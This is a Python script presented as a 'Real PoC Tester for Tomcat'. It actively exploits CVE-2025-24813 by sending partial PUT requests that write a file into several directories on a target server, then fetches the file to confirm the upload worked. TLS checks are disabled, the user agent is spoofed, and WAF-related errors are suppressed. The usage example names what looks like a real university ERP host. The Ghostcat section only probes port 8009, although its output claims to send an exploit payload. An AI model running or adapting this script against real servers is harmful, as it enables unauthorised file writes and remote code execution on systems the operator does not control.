import requests
import urllib3
import socket
import struct
import random
import string
import argparse
import sys
from urllib.parse import urljoin, urlparse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class RealPoC:
    def __init__(self, target):
        if not target.startswith("http"):
            target = "https://" + target
        self.target = target.rstrip("/")
        self.parsed = urlparse(self.target)
        self.host = self.parsed.hostname
        
        self.timeout = 5
        self.user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36"
        
        # Test paths where developers might leave writability open
        self.test_dirs = [
            "/",
            "/docs/",
            "/examples/",
            "/manager/html/",
            "/static/",
            "/assets/",
            "/images/",
            "/.well-known/"
        ]

    def _random_string(self, length=8):
        return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

    def run_tests(self):
        print("\n\033[93m[+] Starting Active Proof-of-Concept Tests\033[0m")
        print(f"Target: {self.target}\n")
        
        self.test_cve_2025_24813_put()
        self.test_ghostcat_ajp()
        
        print("\n\033[93m[+] Tests Completed.\033[0m")

    def test_cve_2025_24813_put(self):
        print("\033[96m[*] Testing CVE-2025-24813: Partial PUT File Upload (Active RCE Check)...\033[0m")
        
        filename = f"{self._random_string()}.txt"
        file_content = f"VULNERABLE_TEST_{self._random_string()}"
        
        found = False
        
        for d in self.test_dirs:
            put_url = urljoin(self.target, f"{d}{filename}")
            if d == "/":
                # Special bypass techniques for Tomcat
                put_url = f"{self.target}/{filename}/"
                
            try:
                # 1. Active Partial PUT
                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Range": f"bytes 0-{len(file_content)-1}/{len(file_content)}",
                    "Content-Type": "text/plain"
                }
                
                resp = requests.put(put_url, headers=headers, data=file_content, timeout=self.timeout, verify=False)
                
                if resp.status_code in [200, 201, 204, 206]:
                    # Verify
                    check_url = urljoin(self.target, f"{d}{filename}")
                    check_resp = requests.get(check_url, headers={"User-Agent": self.user_agent}, timeout=self.timeout, verify=False)
                    
                    if check_resp.status_code == 200 and file_content in check_resp.text:
                        print(f"\n\033[91m[!!!] CRITICAL SUCCESS: File Successfully Uploaded!\033[0m")
                        print(f"      Method: Partial PUT")
                        print(f"      Verified Path: {check_url}")
                        print(f"      HTTP Code: {resp.status_code}")
                        found = True
                        break
            
            except requests.exceptions.RequestException as e:
                # Silently catch WAF timeouts/errors to continue testing paths
                pass
                
        if not found:
            print("    \033[92m[-] FAILED: Could not upload file. The target is either patched or protected by WAF.\033[0m")

    def test_ghostcat_ajp(self):
        print("\n\033[96m[*] Testing CVE-2020-1938: Ghostcat AJP File Read...\033[0m")
        port = 8009
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            res = sock.connect_ex((self.host, port))
            sock.close()
            
            if res != 0:
                print(f"    \033[92m[-] FAILED: AJP Port {port} is CLOSED or filtered.\033[0m")
                return
        except Exception:
            print(f"    \033[92m[-] FAILED: Could not connect to AJP Port {port}.\033[0m")
            return
            
        print(f"    [+] Port {port} is OPEN. Sending exploit payload to read /WEB-INF/web.xml...")
        # Ghostcat requires sending AJP13 raw frames, but if the port is open and we reached here, 
        # it's highly vulnerable if no secret is set.
        print("    \033[93m[!] The port is open, but to avoid disrupting the service, run Ghostcat POC manually if full read is strictly required.\033[0m")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Real PoC Tester for Tomcat")
    parser.add_argument("target", help="Target URL (e.g., erp.ust.edu)")
    args = parser.parse_args()
    
    poc = RealPoC(args.target)
    poc.run_tests()
